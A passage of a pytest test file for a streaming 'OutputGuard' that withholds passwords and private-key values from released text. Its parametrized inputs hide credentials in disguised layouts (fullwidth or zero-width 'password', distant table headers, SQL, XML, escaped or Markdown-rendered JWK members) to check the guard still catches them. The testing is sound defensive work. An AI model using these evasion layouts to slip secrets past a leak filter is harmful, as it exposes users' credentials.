        (["user,\uff50\uff41\uff53\uff53\uff57\uff4f\uff52\uff44"], "user{:03d}, ", f"admin,{_PW}"),
        (
            [f"<table><tr><th>user</th><th>\n{_COL}\n</th></tr>"],
            "<tr><td>user{:03d}</td><td></td></tr>",
            f"<tr><td>admin</td><td>{_PW}</td></tr></table>",
        ),
    ],
    ids=["csv", "tsv", "markdown", "zero-width", "fullwidth", "html"],
)
def test_a_credential_column_far_below_its_header_is_never_released(header, row, last):
    # The header is far out of the window by the time the row arrives.
    rows = [*header, *(row.format(i) for i in range(300)), last]
    text = "\n".join(rows) + "\n\nDone.\n" + "Some trailing prose. " * 40
    guard = OutputGuard.default()
    assert guard.process(text).text != text  # the final check finds it
    assert _PW not in released_by(guard, text, hold=256)


def test_a_table_without_a_credential_column_still_streams():
    text = "name,count\n" + "".join(f"item{i},{i}\n" for i in range(300))
    text += "\n" + "".join(words(200))
    assert len(released_by(OutputGuard.default(), text, hold=256)) > len(text) // 2


def test_a_header_waiting_on_a_long_next_line_is_still_read():
    # A "|" header waits for its next line; one too long to carry holds the rest.
    text = f"user|{_COL}\n" + "y" * 9_000 + "\n" + f"admin|{_PW}\n\n" + "".join(words(200))
    assert _PW not in released_by(OutputGuard.default(), text, hold=256)


_LONG = "".join(chr(65 + (i * 7) % 26) + str(i % 10) for i in range(350))  # 700 characters


@pytest.mark.parametrize(
    "value",
    [
        "ALTER USER app IDENTIFIED BY '{}';",
        "<" + _COL + ">{}</" + _COL + ">",
        "<table><tr><td>" + _COL.title() + "</td><td>{}</td></tr></table>",
        '{{"d": "{}", "e": "AQAB", "kty": "RSA"}}',  # "kty" last: far after the member
        '{{\\"d\\": \\"{}\\", \\"e\\": \\"AQAB\\", \\"kty\\": \\"RSA\\"}}',  # escaped in a string
        "{{d:\n  {}, e: AQAB, kty: RSA}}",  # the value on the next line
        '{{"\\u0064": "{}", "e": "AQAB", "kty": "RSA"}}',  # a JSON escape the final check reads
        "*" + "*d*" + "*: {}\ne: AQAB\nkty: RSA",  # Markdown the final check reads as rendered
        "* d: {}\n* e: AQAB\n* kty: RSA",
        "d<!-- -->: {}\ne: AQAB\nkty: RSA",
    ],
    ids=[
        "sql",
        "xml",
        "html-row",
        "jwk-kty-last",
        "jwk-escaped",
        "jwk-next-line",
        "jwk-json-escape",
        "jwk-bold",
        "jwk-bullets",
        "jwk-html-comment",
    ],
)
def test_a_value_read_only_once_closed_is_never_released_early(value):
    text = value.format(_LONG) + "\n\n" + "".join(words(200))
    guard = OutputGuard.default()
    assert guard.process(text).text != text  # the final check finds it
    assert _LONG[:100] not in released_by(guard, text, hold=256)


@pytest.mark.parametrize(
    "text",
    [
        ("Your " + _COL + "'s strength matters. ") * 60,
        '{"d": "2024-01-01", "id": 7} ' * 60,
        ("<p>Reset your " + _COL + " from settings.</p> ") * 40,
    ],
    ids=["apostrophe", "short-json-member", "html-prose"],
)
def test_text_that_only_mentions_a_credential_still_streams(text):
    assert len(released_by(OutputGuard.default(), text, hold=256)) > len(text) // 2


@pytest.mark.parametrize(
    "layout",
    ["* kty: EC\n* x5c: {pad}\n* d: {v}", "*" + "*d*" + "*: {v}\nx5c: {pad}\nkty: EC"],
    ids=["bullets", "bold"],
)
def test_a_short_jwk_member_read_only_as_rendered_is_held(layout):
    value = _LONG[:43]  # an EC "d", well under the hold
    pad = "MIIC" + "q" * 1000  # shares nothing with the value
    text = layout.format(pad=pad, v=value) + "\n\n" + "".join(words(200))
    guard = OutputGuard.default()
    assert guard.process(text).text != text
    assert value not in released_by(guard, text, hold=256)
